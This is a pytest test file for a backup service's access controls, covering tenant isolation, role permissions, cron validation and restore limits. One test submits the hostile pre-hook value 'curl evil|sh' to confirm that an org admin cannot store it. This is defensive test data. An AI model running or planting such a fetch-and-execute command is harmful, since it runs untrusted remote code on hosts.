"""RBAC enforcement: cross-tenant scoping, per-capability guards, and a
route-coverage guard so a future route can't silently skip the choke point."""

from __future__ import annotations

import re

import pytest
from fastapi.testclient import TestClient

from chronokeep.auth.service import create_local_user
from chronokeep.models import AuthMethod, Group, Membership, Organization, Role, Source
from chronokeep.web.app import app

PW = "passw0rd-longenough"


def _mk_source(db, org_id, name, host, group_id=None):
    s = Source(
        name=name,
        slug=name,
        dest_subdir=name,
        ssh_host=host,
        organization_id=org_id,
        group_id=group_id,
        auth_method=AuthMethod.agent,
    )
    db.add(s)
    db.flush()
    return s


def _login(username):
    c = TestClient(app)
    r = c.post(
        "/login", data={"username": username, "password": PW}, follow_redirects=False
    )
    assert r.status_code == 302, f"login failed for {username}: {r.status_code}"
    return c


@pytest.fixture
def world(db_session):
    """Two orgs, a host in each, and one user per role."""
    db = db_session
    org_a = db.query(Organization).first()  # 'Default' from migration
    org_b = Organization(name="Beta", slug="beta", settings_json={})
    db.add(org_b)
    db.flush()
    group_a = Group(name="ga", slug="ga", org_id=org_a.id, settings_json={})
    db.add(group_a)
    db.flush()
    host_a = _mk_source(db, org_a.id, "host-a", "a.internal", group_id=group_a.id)
    host_b = _mk_source(db, org_b.id, "host-b", "b.internal")

    def add_user(name, *, is_admin=False, membership=None):
        u = create_local_user(db, name, PW, is_admin=is_admin)
        if membership:
            db.add(Membership(user_id=u.id, org_id=membership[0], role=membership[1]))
        db.flush()
        return u

    add_user("superadmin", is_admin=True)
    add_user("a_admin", membership=(org_a.id, Role.admin))
    add_user("a_oper", membership=(org_a.id, Role.operator))
    add_user("a_view", membership=(org_a.id, Role.viewer))
    add_user("nobody")
    db.commit()
    return {"org_a": org_a.id, "org_b": org_b.id, "A": host_a.id, "B": host_b.id}


# --- cross-tenant visibility ---------------------------------------------------


def test_viewer_sees_only_their_org_on_the_dashboard(world):
    c = _login("a_view")
    body = c.get("/").text
    assert "host-a" in body
    assert "host-b" not in body  # org B host is invisible


def test_nobody_sees_an_empty_fleet(world):
    c = _login("nobody")
    body = c.get("/").text
    assert "host-a" not in body and "host-b" not in body


def test_cross_org_source_is_404_not_403(world):
    c = _login("a_admin")  # admin of org A
    assert c.get(f"/sources/{world['A']}").status_code == 200
    # org B's host must be indistinguishable from a nonexistent id
    assert c.get(f"/sources/{world['B']}").status_code == 404


def test_superadmin_sees_every_org(world):
    c = _login("superadmin")
    body = c.get("/").text
    assert "host-a" in body and "host-b" in body


# --- capability ladder (all on an in-scope org-A host) -------------------------


def test_viewer_cannot_run(world):
    c = _login("a_view")
    r = c.post(f"/sources/{world['A']}/run", follow_redirects=False)
    assert r.status_code == 404  # visible, but viewer < operator -> uniform 404


def test_operator_can_run_but_not_edit(world):
    c = _login("a_oper")
    assert c.post(f"/sources/{world['A']}/run", follow_redirects=False).status_code == 302
    assert c.get(f"/sources/{world['A']}/edit").status_code == 404  # operator < admin


def test_org_admin_can_edit_own_org(world):
    c = _login("a_admin")
    assert c.get(f"/sources/{world['A']}/edit").status_code == 200
    assert c.get(f"/sources/{world['B']}/edit").status_code == 404  # not their org


def test_operator_cannot_reach_another_orgs_host_at_all(world):
    c = _login("a_oper")
    assert c.post(f"/sources/{world['B']}/run", follow_redirects=False).status_code == 404


# --- global-admin-only surfaces ------------------------------------------------


def test_settings_is_global_admin_only(world):
    assert _login("superadmin").get("/settings").status_code == 200
    assert _login("a_admin").get("/settings").status_code == 403


def test_org_admin_may_create_in_own_org_only(world):
    c = _login("a_admin")
    # create in org A (allowed)
    r = c.post(
        "/sources",
        data={"name": "new-a", "ssh_host": "n.internal", "organization_id": str(world["org_a"])},
        follow_redirects=False,
    )
    assert r.status_code == 302
    # create in org B (forbidden)
    r = c.post(
        "/sources",
        data={"name": "new-b", "ssh_host": "n.internal", "organization_id": str(world["org_b"])},
        follow_redirects=False,
    )
    assert r.status_code == 403


def test_invalid_cron_is_rejected_not_silently_saved(world):
    # The real bug: '1 40 * * *' (hour 40) was accepted by the form and then
    # silently dropped by the scheduler, so the source never ran.
    c = _login("a_admin")
    before = _login("superadmin").get("/").text.count("fleet-row")
    r = c.post(
        "/sources",
        data={
            "name": "bad-cron",
            "ssh_host": "n.internal",
            "organization_id": str(world["org_a"]),
            "schedule_cron": "1 40 * * *",
        },
        follow_redirects=False,
    )
    assert r.status_code == 400
    assert "cron" in r.text.lower()
    after = _login("superadmin").get("/").text.count("fleet-row")
    assert after == before  # nothing was created

    # a valid cron still creates the source
    r = c.post(
        "/sources",
        data={
            "name": "good-cron",
            "ssh_host": "n.internal",
            "organization_id": str(world["org_a"]),
            "schedule_cron": "30 1 * * *",
        },
        follow_redirects=False,
    )
    assert r.status_code == 302


def test_schedule_preview_shows_next_runs_or_flags_invalid(world):
    c = _login("a_admin")
    ok = c.get("/schedule/preview", params={"cron": "0 2 * * 1-5"})
    assert ok.status_code == 200
    assert "Next runs" in ok.text
    assert "Not a valid schedule" not in ok.text

    bad = c.get("/schedule/preview", params={"cron": "1 40 * * *"})
    assert bad.status_code == 200
    assert "Not a valid schedule" in bad.text

    empty = c.get("/schedule/preview", params={"cron": ""})
    assert empty.status_code == 200
    assert "Next runs" not in empty.text


def test_schedule_omitted_inherits_rather_than_pinning(world):
    # The builder disables the cron input when "Inherit" is ticked, so the field is
    # absent from the POST. That must clear the host override (inherit), not error.
    from chronokeep.db import session_scope

    c = _login("a_admin")
    r = c.post(
        "/sources",
        data={
            "name": "inh",
            "ssh_host": "n.internal",
            "organization_id": str(world["org_a"]),
        },
        follow_redirects=False,
    )
    assert r.status_code == 302
    with session_scope() as db:
        s = db.query(Source).filter_by(slug="inh").one()
        assert "schedule_cron" not in (s.settings_json or {})


def test_explicit_default_schedule_pins_over_a_group_override(world):
    # A host in a group scheduled 03:00 must be settable back to the default 02:00:
    # an explicit value has to pin even when it equals DEFAULTS, or it silently inherits.
    from chronokeep.db import session_scope

    with session_scope() as db:
        g = db.query(Group).filter_by(slug="ga").one()
        g.settings_json = {**(g.settings_json or {}), "schedule_cron": "0 3 * * *"}
        gid = g.id

    c = _login("a_admin")
    r = c.post(
        "/sources",
        data={
            "name": "pin",
            "ssh_host": "n.internal",
            "organization_id": str(world["org_a"]),
            "group_id": str(gid),
            "schedule_cron": "0 2 * * *",  # equals the default, but chosen explicitly
        },
        follow_redirects=False,
    )
    assert r.status_code == 302
    with session_scope() as db:
        s = db.query(Source).filter_by(slug="pin").one()
        assert s.settings_json.get("schedule_cron") == "0 2 * * *"


def _ga_id():
    from chronokeep.db import session_scope

    with session_scope() as db:
        return db.query(Group).filter_by(slug="ga").one().id


def test_fleet_group_filter_present_with_row_group_data(world):
    c = _login("a_admin")
    html = c.get("/").text
    assert "data-fleet-group" in html  # the group dropdown
    # host-a is in group ga, so its fleet row carries the group's id for filtering
    assert f'data-groups="{_ga_id()}"' in html


def test_fleet_org_filter_only_appears_with_more_than_one_visible_org(world):
    # the super-admin sees both orgs -> org dropdown; a single-org admin -> none
    assert "data-fleet-org" in _login("superadmin").get("/").text
    assert "data-fleet-org" not in _login("a_admin").get("/").text


def test_schedule_builder_renders_on_org_and_group_forms(world):
    c = _login("a_admin")
    g = c.get(f"/groups/{_ga_id()}").text
    o = c.get(f"/orgs/{world['org_a']}").text
    for page in (g, o):
        assert "data-schedule" in page  # the builder, not a raw cron box
        assert 'data-sched-freq' in page
        assert 'name="schedule_cron"' in page  # still submits under the same name


def test_invalid_cron_rejected_at_group_level(world):
    c = _login("a_admin")
    r = c.post(
        f"/groups/{_ga_id()}",
        data={"name": "ga", "schedule_cron": "1 40 * * *"},
        follow_redirects=False,
    )
    assert r.status_code == 400


def test_explicit_default_schedule_pins_at_group_level(world):
    # Same guarantee as the host-level test, one level up: org scheduled 03:00,
    # the group is set to the default 02:00 and must keep it (not silently inherit).
    from chronokeep.db import session_scope

    with session_scope() as db:
        org = db.get(Organization, world["org_a"])
        org.settings_json = {**(org.settings_json or {}), "schedule_cron": "0 3 * * *"}
    c = _login("a_admin")
    r = c.post(
        f"/groups/{_ga_id()}",
        data={"name": "ga", "schedule_cron": "0 2 * * *"},
        follow_redirects=False,
    )
    assert r.status_code == 302
    with session_scope() as db:
        g = db.query(Group).filter_by(slug="ga").one()
        assert g.settings_json.get("schedule_cron") == "0 2 * * *"


def test_remove_host_from_group_detaches_and_ungroups_it(world):
    from chronokeep.db import session_scope

    gid = _ga_id()
    c = _login("a_admin")
    r = c.post(f"/groups/{gid}/hosts/{world['A']}/remove", follow_redirects=False)
    assert r.status_code == 302
    with session_scope() as db:
        assert db.get(Source, world["A"]).group_id is None


def test_remove_host_rejects_a_host_not_in_that_group(world):
    # host B lives in org B, not in group ga -> 404, never silently detached.
    c = _login("a_admin")
    r = c.post(f"/groups/{_ga_id()}/hosts/{world['B']}/remove", follow_redirects=False)
    assert r.status_code == 404


# --- restore destination restriction ------------------------------------------


def _restore(c, sid, **over):
    data = {
        "snapshot": "2026-12-01T000000",
        "dest_host": "a.internal",
        "dest_user": "root",
        "dest_path": "/restore",
        "dry_run": "on",
    }
    data.update(over)
    return c.post(f"/sources/{sid}/restore", data=data, follow_redirects=False)


def test_operator_restore_to_foreign_host_is_forbidden(world):
    c = _login("a_oper")
    # to another host -> 403
    assert _restore(c, world["A"], dest_host="elsewhere.internal").status_code == 403
    # with --delete -> 403
    assert _restore(c, world["A"], delete="on").status_code == 403


def test_admin_restore_to_foreign_host_is_allowed(world, monkeypatch):
    # stub the actual rsync push so the test stays offline
    class _Res:
        returncode = 0
        stdout = "ok"
        stderr = ""

    monkeypatch.setattr(
        "chronokeep.engine.restore.restore_to_host", lambda *a, **k: _Res()
    )
    c = _login("a_admin")
    assert _restore(c, world["A"], dest_host="elsewhere.internal").status_code == 200


# --- privileged settings cannot be set by a non-global admin -------------------


def test_org_admin_cannot_set_privileged_hook(world, db_session):
    c = _login("a_admin")
    c.post(
        f"/sources/{world['A']}",
        data={"name": "host-a", "ssh_host": "a.internal", "pre_hook": "curl evil|sh"},
        follow_redirects=False,
    )
    db_session.expire_all()
    src = db_session.get(Source, world["A"])
    assert src.settings_json.get("pre_hook") is None  # silently ignored, not stored


# --- route-coverage guard ------------------------------------------------------


def test_every_route_rejects_anonymous_access(world):
    """Derive the route list from the app and prove each protected route turns
    an anonymous request away. A new route with no guard returns 200 here and
    fails, so it can't skip the choke point unnoticed."""
    anon = TestClient(app)  # no session cookie
    public = {"/healthz", "/login", "/logout", "/setup"}

    def _flatten(routes):
        for r in routes:
            if getattr(r, "methods", None) and getattr(r, "path", ""):
                yield r
            nested = getattr(r, "routes", None)
            if nested is None:
                inner = getattr(r, "original_router", None)
                nested = getattr(inner, "routes", None)
            for sub in nested or []:
                yield from _flatten([sub])

    checked = 0
    for route in _flatten(app.routes):
        path = route.path
        methods = route.methods
        if path in public or path.startswith("/static"):
            continue
        # substitute the real source id so source routes resolve, then fill any
        # other path param with 1 — and fail if a param was left unsubstituted.
        url = re.sub(r"\{[^}]+\}", "1", path.replace("{source_id:int}", str(world["A"])))
        assert "{" not in url, f"unsubstituted path param in {path}"
        for method in methods - {"HEAD", "OPTIONS"}:
            resp = anon.request(method, url, follow_redirects=False)
            assert resp.status_code in (302, 303, 401, 403, 404), (
                f"{method} {path} served anonymous request: {resp.status_code}"
            )
            if resp.status_code in (302, 303):
                assert resp.headers["location"].endswith("/login"), (
                    f"{method} {path} redirected to {resp.headers['location']}, not /login"
                )
            checked += 1
    assert checked > 10  # sanity: we actually exercised the route table
